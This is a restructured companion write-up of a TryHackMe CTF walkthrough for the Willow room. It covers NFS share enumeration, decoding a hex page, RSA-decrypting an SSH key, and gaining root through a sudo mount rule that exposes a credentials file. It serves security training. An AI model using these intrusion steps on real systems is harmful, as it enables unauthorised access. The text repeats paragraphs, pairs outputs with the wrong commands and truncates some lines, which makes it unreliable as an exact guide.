# Willow

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EFEEBE106ACB0A8E`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Willow/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Willow/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Willow room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Willow room, there are tons of stuff that's worth learning! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Willow and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- NFS on Port 2049
- NFS on Port 2049 (command 2)
- NFS on Port 2049 (command 3)
- HTTP on Port 80

## Tools

nmap, python, file, steghide, john

## Phases

### analysis: NFS on Port 2049

Let's enumerate NFS first! To list all shared mounts in the target machine, I'll use showmount: Shared mount: Found /var/failsafe share. Next, we can mount the share: Mounting the share: Found file rsa_keys, I'm not sure what we can do with it at the moment. Let's enumerate the HTTP port.

Documented artifact:
┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# showmount -e $RHOSTS                  
Export list for {target_ip}:
/var/failsafe *

**Expected:** ┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# ls -lah ./share 
total 12K
drwxr--r-- 2 nobody nogroup 4.0K Jan 30  2020 .
drwxr-xr-x 4 root   root    4.0K Sep  1 08:56 ..
-rw-r--r-- 1 root   root      62 Jan 30  2020 rsa_keys

### analysis: NFS on Port 2049 (command 2)

Let's enumerate NFS first! To list all shared mounts in the target machine, I'll use showmount: Shared mount: Found /var/failsafe share. Next, we can mount the share: Mounting the share: Found file rsa_keys, I'm not sure what we can do with it at the moment. Let's enumerate the HTTP port.

Documented artifact:
┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# mkdir share                  
                                                                                                                      
┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# mount $RHOSTS:/var/failsafe ./share

**Expected:** ┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# ls -lah ./share 
total 12K
drwxr--r-- 2 nobody nogroup 4.0K Jan 30  2020 .
drwxr-xr-x 4 root   root    4.0K Sep  1 08:56 ..
-rw-r--r-- 1 root   root      62 Jan 30  2020 rsa_keys

### analysis: NFS on Port 2049 (command 3)

Let's enumerate NFS first! To list all shared mounts in the target machine, I'll use showmount: Shared mount: Found /var/failsafe share. Next, we can mount the share: Mounting the share: Found file rsa_keys, I'm not sure what we can do with it at the moment. Let's enumerate the HTTP port.

Documented artifact:
┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# cat ./share/rsa_keys 
Public Key Pair: (23, 37627)
Private Key Pair: (61527, 37627)

**Expected:** ┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# ls -lah ./share 
total 12K
drwxr--r-- 2 nobody nogroup 4.0K Jan 30  2020 .
drwxr-xr-x 4 root   root    4.0K Sep  1 08:56 ..
-rw-r--r-- 1 root   root      62 Jan 30  2020 rsa_keys

### analysis: HTTP on Port 80

/index.html: What the hell is this lul? It looks like it's encoded as hex, let's decode that: Found username willow. Hmm... We now need to decrypt willow's private SSH key. Note: There is a blog who made by MuirlandOracle explains RSA encryption very detail. Armed with this information, we can try to decrypt the private SSH key: rsa_keys: Break it down to: Note: If you don't understand what is that, I strongly recommend you to read MuirlandOracle's blog that explaining about RSA encryption. Now

Documented artifact:
┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# cat index.hex | xxd -r -p > decoded_index.txt
Hey Willow, here's your SSH Private key -- you know where the decryption key is!
2367 2367 2367 2367 2367 9709 8600 28638 18410 1735 33029 16186 28374 37248 33029 26842 16186 18410 23219 37248 11339 8600 33029 35670 8600 31131 2367 2367 2367 2367 2367 14422 26842 9450 14605 19276 2367 11339 33006 36500 4198 33781 33029 11405 5267 8600 1735 17632 16186 31131 26842 11339 8600 35734 14422 35734 8600 35670 2367 18410 35243 37438 14605 33781 33029 37248 8600 28374 2367 22149 27582 3078 2367 17632 9709 17632 5267 27582 8600 27582 23721 11405 13256 33985 37248 18278 33985 27582 26775 23721 26775 27582 22149 3078 3078 9709 11405 33985 18278 17632 37248 37248 33443 8600 18278 18278 27582 18330 13256 14422 14422 28061 10386 23219 10386 3339 25111 22053 21889 31131 33856 3339 16186 28061 7496 14605 22149 5851 35243 11339 33985 35243 22872 33443 33856 33443 22149 33856 8452 11339 7568 22

**Expected:** Public Key Pair: (23, 37627)
Private Key Pair: (61527, 37627)
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# cat decoded_index.txt 
2367 2367 2367 2367 2367 9709 8600 28638 18410 1735 33029 16186 28374 37248 33029 26842 16186 18410 23219 37248 11339 8600 33029 35670 8600 31131 2367 2367 2367 2367 2367 14422 26842 9450 14605 19276 2367 11339 33006 36500 4198 33781 33029 11405 5267 8600 1735 17632 16186 31131 26842 11339 8600 35734 14422 35734 8600 35670 2367 18410 35243 37438 14605 33781 33029 37248 8600 28374 2367 22149 27582 3078 2367 17632 9709 17632 5267 27582 8600 27582 23721 11405 13256 33985 37248 18278 33985 27582 26775 23721 26775 27582 22149 3078 3078 9709 11405 33985 18278 17632 37248 37248 33443 8600 18278 18278 27582 18330 13256 14422 14422 28061 10386 23219 10386 3339 25111 22053 21889 31131 33856 3339 16186 28061 7496 14605 22149 5851 35243 11339 33985 35243 22872 33443 33856 33443 22149 33856 8452 11339 7568 22053 22149 3947 29609 9709 35243 5851 11405 18199 13256 33215 33985 7568 33215 12244 5444 22053 14605 10386 7496 33215 3339 970
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# python3 decryption.py

┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# cat decypted_priva

### analysis: HTTP on Port 80 (command 2)

/index.html: What the hell is this lul? It looks like it's encoded as hex, let's decode that: Found username willow. Hmm... We now need to decrypt willow's private SSH key. Note: There is a blog who made by MuirlandOracle explains RSA encryption very detail. Armed with this information, we can try to decrypt the private SSH key: rsa_keys: Break it down to: Note: If you don't understand what is that, I strongly recommend you to read MuirlandOracle's blog that explaining about RSA encryption. Now

Documented artifact:
e = 23
d = 61527
n = 37627

**Expected:** Public Key Pair: (23, 37627)
Private Key Pair: (61527, 37627)
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# cat decoded_index.txt 
2367 2367 2367 2367 2367 9709 8600 28638 18410 1735 33029 16186 28374 37248 33029 26842 16186 18410 23219 37248 11339 8600 33029 35670 8600 31131 2367 2367 2367 2367 2367 14422 26842 9450 14605 19276 2367 11339 33006 36500 4198 33781 33029 11405 5267 8600 1735 17632 16186 31131 26842 11339 8600 35734 14422 35734 8600 35670 2367 18410 35243 37438 14605 33781 33029 37248 8600 28374 2367 22149 27582 3078 2367 17632 9709 17632 5267 27582 8600 27582 23721 11405 13256 33985 37248 18278 33985 27582 26775 23721 26775 27582 22149 3078 3078 9709 11405 33985 18278 17632 37248 37248 33443 8600 18278 18278 27582 18330 13256 14422 14422 28061 10386 23219 10386 3339 25111 22053 21889 31131 33856 3339 16186 28061 7496 14605 22149 5851 35243 11339 33985 35243 22872 33443 33856 33443 22149 33856 8452 11339 7568 22053 22149 3947 29609 9709 35243 5851 11405 18199 13256 33215 33985 7568 33215 12244 5444 22053 14605 10386 7496 33215 3339 970
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# python3 decryption.py

┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# cat decypted_priva

### analysis: HTTP on Port 80 (command 3)

/index.html: What the hell is this lul? It looks like it's encoded as hex, let's decode that: Found username willow. Hmm... We now need to decrypt willow's private SSH key. Note: There is a blog who made by MuirlandOracle explains RSA encryption very detail. Armed with this information, we can try to decrypt the private SSH key: rsa_keys: Break it down to: Note: If you don't understand what is that, I strongly recommend you to read MuirlandOracle's blog that explaining about RSA encryption. Now

Documented artifact:
something^e mod n

Or in python:

something ** e % n

**Expected:** Public Key Pair: (23, 37627)
Private Key Pair: (61527, 37627)
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# cat decoded_index.txt 
2367 2367 2367 2367 2367 9709 8600 28638 18410 1735 33029 16186 28374 37248 33029 26842 16186 18410 23219 37248 11339 8600 33029 35670 8600 31131 2367 2367 2367 2367 2367 14422 26842 9450 14605 19276 2367 11339 33006 36500 4198 33781 33029 11405 5267 8600 1735 17632 16186 31131 26842 11339 8600 35734 14422 35734 8600 35670 2367 18410 35243 37438 14605 33781 33029 37248 8600 28374 2367 22149 27582 3078 2367 17632 9709 17632 5267 27582 8600 27582 23721 11405 13256 33985 37248 18278 33985 27582 26775 23721 26775 27582 22149 3078 3078 9709 11405 33985 18278 17632 37248 37248 33443 8600 18278 18278 27582 18330 13256 14422 14422 28061 10386 23219 10386 3339 25111 22053 21889 31131 33856 3339 16186 28061 7496 14605 22149 5851 35243 11339 33985 35243 22872 33443 33856 33443 22149 33856 8452 11339 7568 22053 22149 3947 29609 9709 35243 5851 11405 18199 13256 33215 33985 7568 33215 12244 5444 22053 14605 10386 7496 33215 3339 970
...
┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# python3 decryption.py

┌──(root💀siunam)-[~/ctf/thm/ctf/Willow]
└─# cat decypted_priva

### analysis: willow to root

Sudo Permission: In sudo permission, we can see that we're able to mount anything in /dev/. Let's look at /dev/ directory to see if there are something's odd: hidden_backup?? That's definitely not default in Linux. Let's mount that directory in /tmp/: Ahh! We found root's credentials! Let's Switch User to root: We're root! :D

Documented artifact:
willow@willow-tree:~$ sudo -l
Matching Defaults entries for willow on willow-tree:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User willow may run the following commands on willow-tree:
    (ALL : ALL) NOPASSWD: /bin/mount /dev/*

**Expected:** willow@willow-tree:/dev$ ls -lah
[...]
brw-rw----   1 root disk    202,   5 Sep  2 13:02 hidden_backup
[...]
...
willow@willow-tree:/tmp$ mkdir share

willow@willow-tree:/tmp$ sudo /bin/mount /dev/hidden_backup /tmp/share
willow@willow-tree:/tmp$ ls -lah /tmp/share/
[...]
-rw-r--r--  1 root root   42 Jan 30  2020 creds.txt

willow@willow-tree:/tmp$ cat /tmp/share/creds.txt 
root:{Redacted}
willow:{Redacted}
...
willow@willow-tree:/tmp$ su root
Password: 
<REDACTED_SECRET> whoami;id
root
uid=0(root) gid=0(root) groups=0(root)

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Willow/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Willow/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
